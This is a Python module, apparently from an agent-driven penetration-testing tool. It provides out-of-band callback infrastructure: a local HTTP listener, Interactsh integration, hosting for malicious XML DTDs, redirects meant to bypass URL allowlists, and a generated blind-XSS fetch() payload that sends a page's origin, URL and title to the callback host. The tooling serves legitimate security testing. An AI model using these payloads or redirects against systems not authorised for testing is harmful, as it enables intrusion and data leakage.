"""Out-of-Band (OOB) Callback, Custom-DTD, HTTP Redirector & Collaborator System.

Provides unified OOB interaction testing across local and remote targets:
1. **Local Transport**: Embedded asyncio HTTP listener on 0.0.0.0 / 127.0.0.1 and
   ``host.docker.internal`` for private network/Docker targets, custom XML DTD hosting,
   and HTTP 302/307 redirects to bypass URL allowlists.
2. **Interactsh Transport**: Zero-infrastructure public or self-hosted collaborator
   using the ProjectDiscovery Interactsh protocol for remote bug-bounty targets,
   capturing public HTTP and DNS out-of-band callbacks with cryptographic correlation tokens.
"""

from __future__ import annotations

import asyncio
import json
import logging
import secrets
import tempfile
import threading
from datetime import UTC, datetime
from pathlib import Path
from typing import Any
from urllib.parse import parse_qs, urlsplit

from agents import function_tool

from metis.config import load_settings
from metis.tools.callbacks.interactsh import InteractshClient
from metis.tools.callbacks.transport import resolve_transport_name


logger = logging.getLogger(__name__)


_routes: dict[str, dict[str, Any]] = {}
_hits: list[dict[str, Any]] = []
_acknowledged_hit_keys: set[str] = set()
_BLIND_INJECTION_LEDGER: dict[str, dict[str, Any]] = {}
_callbacks_lock = threading.RLock()
_callbacks_path: Path | None = None
_server: asyncio.AbstractServer | None = None
_bound_port: int = 0
_server_lock = asyncio.Lock()

_callback_targets: list[dict[str, Any]] = []
_interactsh_client: InteractshClient | None = None


def set_callback_targets(targets: list[dict[str, Any]] | None) -> None:
    """Set the active scan targets used by 'auto' transport resolution."""
    global _callback_targets  # noqa: PLW0603
    _callback_targets = list(targets or [])


def get_callback_targets() -> list[dict[str, Any]]:
    """Retrieve the active scan targets."""
    return list(_callback_targets)


def get_interactsh_client() -> InteractshClient:
    """Get or create the singleton InteractshClient instance configured from settings."""
    global _interactsh_client  # noqa: PLW0603
    if _interactsh_client is None:
        settings = load_settings()
        _interactsh_client = InteractshClient(
            server=settings.callback.interactsh_server,
            domain=settings.callback.domain,
            token=settings.callback.interactsh_token,
        )
    return _interactsh_client


def clear_callbacks_state() -> None:
    """Clear registered routes, recorded callback hits, and close remote client sessions."""
    global _interactsh_client  # noqa: PLW0603
    with _callbacks_lock:
        _routes.clear()
        _hits.clear()
        _acknowledged_hit_keys.clear()
        _BLIND_INJECTION_LEDGER.clear()
        if _interactsh_client is not None:
            try:
                _interactsh_client.close()
            except Exception as exc:  # noqa: BLE001
                logger.debug("Exception closing interactsh client: %s", exc)
            _interactsh_client = None


def hydrate_callbacks_from_disk(state_dir: Path) -> None:
    """Point the callbacks store at ``state_dir/callbacks.json`` and load existing entries."""
    global _callbacks_path  # noqa: PLW0603
    _callbacks_path = state_dir / "callbacks.json"
    with _callbacks_lock:
        _routes.clear()
        _hits.clear()
        if not _callbacks_path.exists():
            return
        try:
            data = json.loads(_callbacks_path.read_text(encoding="utf-8"))
        except (OSError, json.JSONDecodeError):
            logger.exception(
                "callbacks.json at %s is unreadable; starting with empty store",
                _callbacks_path,
            )
            return
        if not isinstance(data, dict):
            return
        routes_data = data.get("routes")
        if isinstance(routes_data, dict):
            for k, v in routes_data.items():
                if isinstance(k, str) and isinstance(v, dict):
                    _routes[k] = dict(v)
        hits_data = data.get("hits")
        if isinstance(hits_data, list):
            _hits.extend(dict(item) for item in hits_data if isinstance(item, dict))

        interactsh_state = data.get("interactsh")
        if isinstance(interactsh_state, dict):
            client = get_interactsh_client()
            client.hydrate_state(interactsh_state)

        logger.info(
            "callbacks hydrated from %s (%d route(s), %d hit(s), interactsh_reg=%s)",
            _callbacks_path,
            len(_routes),
            len(_hits),
            bool(interactsh_state and interactsh_state.get("registered")),
        )


def _persist_locked() -> None:
    """Mirror routes, hits, and interactsh state to disk. Callers must hold ``_callbacks_lock``."""
    path = _callbacks_path
    if path is None:
        return
    try:
        interactsh_state = (
            _interactsh_client.export_state() if _interactsh_client is not None else None
        )
        payload = json.dumps(
            {
                "routes": _routes,
                "hits": _hits,
                "interactsh": interactsh_state,
            },
            ensure_ascii=False,
            default=str,
        )
        path.parent.mkdir(parents=True, exist_ok=True)
        with tempfile.NamedTemporaryFile(
            mode="w",
            encoding="utf-8",
            dir=str(path.parent),
            prefix=f".{path.name}.",
            suffix=".tmp",
            delete=False,
        ) as tmp:
            tmp.write(payload)
            tmp_path = Path(tmp.name)
        tmp_path.replace(path)
    except OSError:
        logger.exception("callbacks persist to %s failed", path)


async def stop_callback_server() -> None:
    """Stop the running local callback server and close remote collaborator sessions."""
    global _server, _bound_port, _interactsh_client  # noqa: PLW0603
    async with _server_lock:
        if _server is not None:
            try:
                _server.close()
                await _server.wait_closed()
            except Exception as exc:  # noqa: BLE001
                logger.debug("Exception closing callback server: %s", exc)
            finally:
                _server = None
                _bound_port = 0

    if _interactsh_client is not None:
        try:
            _interactsh_client.close()
        except Exception as exc:  # noqa: BLE001
            logger.debug("Exception closing interactsh client on stop: %s", exc)
        _interactsh_client = None


def _build_route_response(route: dict[str, Any] | None) -> bytes:
    if route is None:
        resp_body = b"OK"
        resp_head = (
            "HTTP/1.1 200 OK\r\n"
            "Content-Type: text/plain; charset=utf-8\r\n"
            f"Content-Length: {len(resp_body)}\r\n"
            "Access-Control-Allow-Origin: *\r\n"
            "Connection: close\r\n\r\n"
        ).encode("iso-8859-1")
        return resp_head + resp_body

    status_code = int(route.get("status_code") or 200)
    content_type = str(route.get("content_type") or "text/plain; charset=utf-8")
    redirect_loc = route.get("redirect_location")
    body_bytes_out = str(route.get("response_body") or "").encode("utf-8")
    reason_phrase = "Found" if status_code in {301, 302, 303, 307, 308} else "OK"
    resp_lines = [
        f"HTTP/1.1 {status_code} {reason_phrase}",
        f"Content-Type: {content_type}",
        f"Content-Length: {len(body_bytes_out)}",
        "Access-Control-Allow-Origin: *",
        "Connection: close",
    ]
    if redirect_loc:
        resp_lines.append(f"Location: {redirect_loc}")
    head_bytes_out = ("\r\n".join(resp_lines) + "\r\n\r\n").encode("iso-8859-1")
    return head_bytes_out + body_bytes_out


async def _handle_client(reader: asyncio.StreamReader, writer: asyncio.StreamWriter) -> None:
    try:
        raw = await asyncio.wait_for(reader.read(65536), timeout=5.0)
        if not raw:
            return
        head_bytes, _, body_bytes = raw.partition(b"\r\n\r\n")
        head_lines = head_bytes.decode("iso-8859-1", errors="replace").split("\r\n")
        req_line = head_lines[0] if head_lines else "GET / HTTP/1.1"
        parts = req_line.split(" ")
        method = parts[0] if parts else "GET"
        raw_target = parts[1] if len(parts) >= 2 else "/"

        split_target = urlsplit(raw_target)
        path = split_target.path or "/"
        query = split_target.query or ""

        headers: dict[str, str] = {}
        for line in head_lines[1:]:
            if ":" in line:
                k, v = line.split(":", 1)
                headers[k.strip()] = v.strip()

        peer = writer.get_extra_info("peername")
        client_ip = str(peer[0]) if isinstance(peer, tuple) and peer else "unknown"

        hit_record: dict[str, Any] = {
            "id": f"hit-{secrets.token_hex(4)}",
            "protocol": "http",
            "transport": "local",
            "method": method,
            "path": path,
            "query": query,
            "query_params": dict(parse_qs(query, keep_blank_values=True)),
            "headers": headers,
            "body": body_bytes.decode("utf-8", errors="replace")[:4096],
            "client_ip": client_ip,
            "timestamp": datetime.now(UTC).strftime("%Y-%m-%d %H:%M:%S UTC"),
        }
        with _callbacks_lock:
            _hits.append(hit_record)
            route = dict(_routes[path]) if path in _routes else None
            _persist_locked()

        writer.write(_build_route_response(route))
        await writer.drain()
    except Exception:  # noqa: BLE001
        logger.debug("Callback client read error", exc_info=True)
    finally:
        writer.close()


async def ensure_callback_server(port: int = 0) -> int:
    """Start the local callback HTTP server if not already running and return its port."""
    global _server, _bound_port  # noqa: PLW0603
    async with _server_lock:
        if _server is not None and _bound_port > 0:
            return _bound_port
        try:
            srv = await asyncio.start_server(
                _handle_client,
                host="0.0.0.0",  # nosec B104
                port=port,
            )
        except OSError:
            srv = await asyncio.start_server(_handle_client, host="127.0.0.1", port=port)
        sockets: list[Any] = list(srv.sockets or [])
        actual_port = int(sockets[0].getsockname()[1]) if sockets else port
        _server = srv
        _bound_port = actual_port
        return actual_port


def _record_blind_injection_entry(
    corr_token: str,
    norm_path: str,
    injection_point: str,
    request_id: str,
) -> None:
    """Record where a blind OAST callback token was planted for delayed correlation."""
    if not (injection_point.strip() or request_id.strip()):
        return
    with _callbacks_lock:
        _BLIND_INJECTION_LEDGER[corr_token.lower()] = {
            "correlation_token": corr_token,
            "path": norm_path,
            "injection_point": injection_point.strip(),
            "request_id": request_id.strip(),
        }


def _attach_blind_xss_telemetry(result: dict[str, Any]) -> dict[str, Any]:
    """Attach inline JS telemetry snippet guidance for proving DOM execution on OAST endpoints."""
    cb_url = str(
        result.get("tokenized_callback_url")
        or result.get("endpoint_url")
        or result.get("http_url")
        or ""
    )
    if cb_url:
        sep = "&" if "?" in cb_url else "?"
        telemetry_fetch = (
            f"fetch('{cb_url}{sep}origin='+encodeURIComponent(location.origin)"
            "+'&url='+encodeURIComponent(location.href)"
            "+'&title='+encodeURIComponent(document.title))"
        )
        result["blind_xss_telemetry"] = {
            "telemetry_fetch_expression": telemetry_fetch,
            "note": (
                "Interactsh remote servers do not serve custom JS files. Prefer inline execution "
                "using telemetry_fetch_expression so callbacks capture location.origin and document.title, "
                "proving real JavaScript execution rather than passive link prefetch or SSRF."
            ),
        }
    return result


async def register_callback_route(
    path: str = "/oob",
    response_body: str = "OK",
    status_code: int = 200,
    content_type: str = "text/plain",
    redirect_location: str | None = None,
    correlation_token: str | None = None,
    transport: str | None = None,
    injection_point: str = "",
    request_id: str = "",
) -> dict[str, Any]:
    """Register an HTTP or OAST route and return its endpoint information."""
    norm_path = "/" + (path or "oob").strip().lstrip("/")
    corr_token = correlation_token or f"oob-{secrets.token_hex(6)}"
    _record_blind_injection_entry(corr_token, norm_path, injection_point, request_id)

    selected_transport = resolve_transport_name(
        requested=transport,
        targets=_callback_targets,
    )

    if selected_transport == "interactsh":
        client = get_interactsh_client()
        result = client.generate_endpoint(
            path=norm_path,
            correlation_token=corr_token,
            response_body=response_body,
            status_code=status_code,
            content_type=content_type,
            redirect_location=redirect_location,
        )
        with _callbacks_lock:
            _routes[norm_path] = result["route"]
            _persist_locked()
        if injection_point.strip() or request_id.strip():
            result["injection_metadata"] = _BLIND_INJECTION_LEDGER.get(corr_token.lower())
        return _attach_blind_xss_telemetry(result)

    # Local transport path
    actual_port = await ensure_callback_server(0)
    status = int(status_code)
    if redirect_location and status == 200:
        status = 302

    route_cfg: dict[str, Any] = {
        "path": norm_path,
        "response_body": response_body or "",
        "status_code": status,
        "content_type": content_type or "text/plain",
        "redirect_location": (redirect_location or "").strip() or None,
        "correlation_token": corr_token,
        "transport": "local",
    }
    with _callbacks_lock:
        _routes[norm_path] = route_cfg
        _persist_locked()

    base_url = f"http://127.0.0.1:{actual_port}{norm_path}"
    docker_gateway_url = f"http://host.docker.internal:{actual_port}{norm_path}"
    tokenized_url = f"{base_url}?token={corr_token}"
    tokenized_docker_url = f"{docker_gateway_url}?token={corr_token}"

    local_result: dict[str, Any] = {
        "success": True,
        "transport": "local",
        "port": actual_port,
        "endpoint_url": base_url,
        "docker_gateway_url": docker_gateway_url,
        "tokenized_callback_url": tokenized_url,
        "tokenized_docker_gateway_url": tokenized_docker_url,
        "correlation_token": corr_token,
        "route": route_cfg,
    }
    if injection_point.strip() or request_id.strip():
        local_result["injection_metadata"] = _BLIND_INJECTION_LEDGER.get(corr_token.lower())
    return _attach_blind_xss_telemetry(local_result)


def _poll_remote_hits_locked() -> None:
    """Poll the remote interactsh client if registered and merge newly arrived hits."""
    if _interactsh_client is None or not _interactsh_client.registered:
        return
    try:
        new_hits = _interactsh_client.poll(timeout=3.0)
        if new_hits:
            with _callbacks_lock:
                _hits.extend(new_hits)
                _persist_locked()
    except Exception as exc:  # noqa: BLE001
        logger.debug("Failed polling remote collaborator: %s", exc)


def get_recorded_hits(
    path_filter: str | None = None,
    token_filter: str | None = None,
    poll_remote: bool = True,
) -> list[dict[str, Any]]:
    """Retrieve captured callback hits optionally filtered by path or token substring."""
    if poll_remote:
        _poll_remote_hits_locked()

    with _callbacks_lock:
        items = [dict(h) for h in _hits]
        routes_snap = {k: dict(v) for k, v in _routes.items()}
        ledger_snap = {k: dict(v) for k, v in _BLIND_INJECTION_LEDGER.items()}
    if path_filter and path_filter.strip():
        sub = path_filter.strip().lower()
        items = [h for h in items if sub in str(h.get("path") or "").lower()]
    if token_filter and token_filter.strip():
        tok = token_filter.strip().lower()
        items = [
            h
            for h in items
            if tok in str(h.get("query") or "").lower()
            or tok in str(h.get("body") or "").lower()
            or tok in str(h.get("path") or "").lower()
            or tok in json.dumps(h.get("headers") or {}).lower()
            or tok in str(h.get("full_id") or "").lower()
            or tok in str(h.get("id") or "").lower()
        ]
    if ledger_snap:
        for h in items:
            for ident in _hit_identifiers(h, routes_snap):
                if ident in ledger_snap:
                    h["injection_metadata"] = ledger_snap[ident]
                    break
    return items


@function_tool(strict_mode=False)
async def configure_callback_endpoint(
    path: str = "/oob",
    response_body: str = "OK",
    status_code: int = 200,
    content_type: str = "text/plain",
    redirect_location: str | None = None,
    transport: str | None = None,
    injection_point: str = "",
    request_id: str = "",
) -> str:
    """Configure an Out-of-Band (OOB) callback endpoint for blind vulnerability testing.

    Automatically selects the best transport:
    1. 'interactsh': Public or self-hosted collaborator for remote targets (e.g. public
       bug-bounty web apps), minting real public HTTP and DNS URLs.
    2. 'local': Embedded HTTP server for localhost, Docker, and private network targets,
       custom XML DTD payload hosting, and HTTP 302/307 redirects to bypass URL allowlists.

    Args:
        path: URL path on the callback endpoint (e.g. ``/evil.dtd``, ``/redirect``, ``/oob``).
        response_body: Body content to serve when the target requests ``path`` (local transport).
        status_code: HTTP status code to return (default ``200``; use ``302`` or ``307``).
        content_type: MIME ``Content-Type`` header (e.g. ``application/xml-dtd``).
        redirect_location: Optional target ``Location`` URL when serving a ``301/302/307`` redirect.
        transport: Optional transport override: 'auto' (default), 'local', or 'interactsh'.
        injection_point: Optional endpoint/parameter description where this token will be planted
            (e.g. ``POST /api/tickets -> body.subject``) for delayed Blind XSS correlation.
        request_id: Optional Caido ``request_id`` that planted this token.
    """
    res = await register_callback_route(
        path=path,
        response_body=response_body,
        status_code=status_code,
        content_type=content_type,
        redirect_location=redirect_location,
        transport=transport,
        injection_point=injection_point,
        request_id=request_id,
    )
    return json.dumps(res)


@function_tool(strict_mode=False)
def check_callback_hits(
    path_filter: str | None = None,
    token_filter: str | None = None,
) -> str:
    """Check captured Out-of-Band (OOB) HTTP/DNS requests received by callback listeners.

    Polls both local listeners and remote Interactsh collaborator sessions on demand,
    merging and deduplicating interaction records.

    Args:
        path_filter: Optional substring filter on the request path (e.g. ``/evil.dtd`` or ``/oob``).
        token_filter: Optional correlation token or substring to search across
            query/body/headers/domain.
    """
    items = get_recorded_hits(path_filter=path_filter, token_filter=token_filter, poll_remote=True)
    return json.dumps(
        {
            "success": True,
            "hit_count": len(items),
            "verified_oob_interaction": len(items) > 0,
            "hits": items,
        }
    )


def _hit_identifiers(hit: dict[str, Any], routes: dict[str, dict[str, Any]]) -> list[str]:
    """Extract correlation tokens, paths, and IDs identifying a callback hit."""
    ids: list[str] = []
    for k in ("correlation_token", "full_id", "id"):
        val = str(hit.get(k) or "").strip().lower()
        if val and val not in ids:
            ids.append(val)
    q_str = str(hit.get("query") or "").strip()
    if q_str:
        parsed_q = parse_qs(q_str)
        for t_val in parsed_q.get("token", []):
            tok = str(t_val).strip().lower()
            if tok and tok not in ids:
                ids.append(tok)
    path_str = str(hit.get("path") or "").strip()
    if path_str and path_str != "/":
        norm_p = path_str.lower()
        if norm_p not in ids:
            ids.append(norm_p)
        route_cfg = routes.get(path_str) or routes.get(norm_p)
        if isinstance(route_cfg, dict):
            r_tok = str(route_cfg.get("correlation_token") or "").strip().lower()
            if r_tok and r_tok not in ids:
                ids.append(r_tok)
    for route_cfg in routes.values():
        r_tok = str(route_cfg.get("correlation_token") or "").strip().lower()
        if (
            r_tok
            and r_tok not in ids
            and (
                r_tok in str(hit.get("full_id") or "").lower()
                or r_tok in str(hit.get("query") or "").lower()
                or r_tok in str(hit.get("path") or "").lower()
                or r_tok in str(hit.get("body") or "").lower()
            )
        ):
            ids.append(r_tok)
    return ids


def acknowledge_callback_hits(tokens_or_paths: list[str] | None = None) -> None:
    """Mark specific callback correlation tokens or paths as reviewed/acknowledged."""
    with _callbacks_lock:
        if tokens_or_paths is None:
            for h in _hits:
                for ident in _hit_identifiers(h, _routes):
                    _acknowledged_hit_keys.add(ident)
        else:
            for item in tokens_or_paths:
                val = str(item or "").strip().lower()
                if val:
                    _acknowledged_hit_keys.add(val)


def sweep_all_pending_callbacks(
    reported_texts: list[str] | None = None,
    poll_remote: bool = True,
) -> dict[str, Any]:
    """Perform a final global OAST callback sweep across all registered routes and hits.

    Detects delayed/asynchronous Out-of-Band (HTTP/DNS) callbacks (e.g. from background
    Celery/Sidekiq/PDF/webhook workers) that arrived after subagents exited and have not
    been cited in any vulnerability report.
    """
    all_hits = get_recorded_hits(poll_remote=poll_remote)
    with _callbacks_lock:
        routes_snapshot = {k: dict(v) for k, v in _routes.items()}
        acked_snapshot = set(_acknowledged_hit_keys)

    combined_reports = "\n".join(str(t) for t in (reported_texts or [])).lower()
    unreported_hits: list[dict[str, Any]] = []

    for hit in all_hits:
        idents = _hit_identifiers(hit, routes_snapshot)
        is_accounted = False
        for ident in idents:
            if ident in acked_snapshot or (ident and len(ident) >= 4 and ident in combined_reports):
                is_accounted = True
                break
        if not is_accounted:
            unreported_hits.append(hit)

    return {
        "total_registered_routes": len(routes_snapshot),
        "total_hits": len(all_hits),
        "unreported_hits": unreported_hits,
        "has_unreported_oob_hits": len(unreported_hits) > 0,
    }
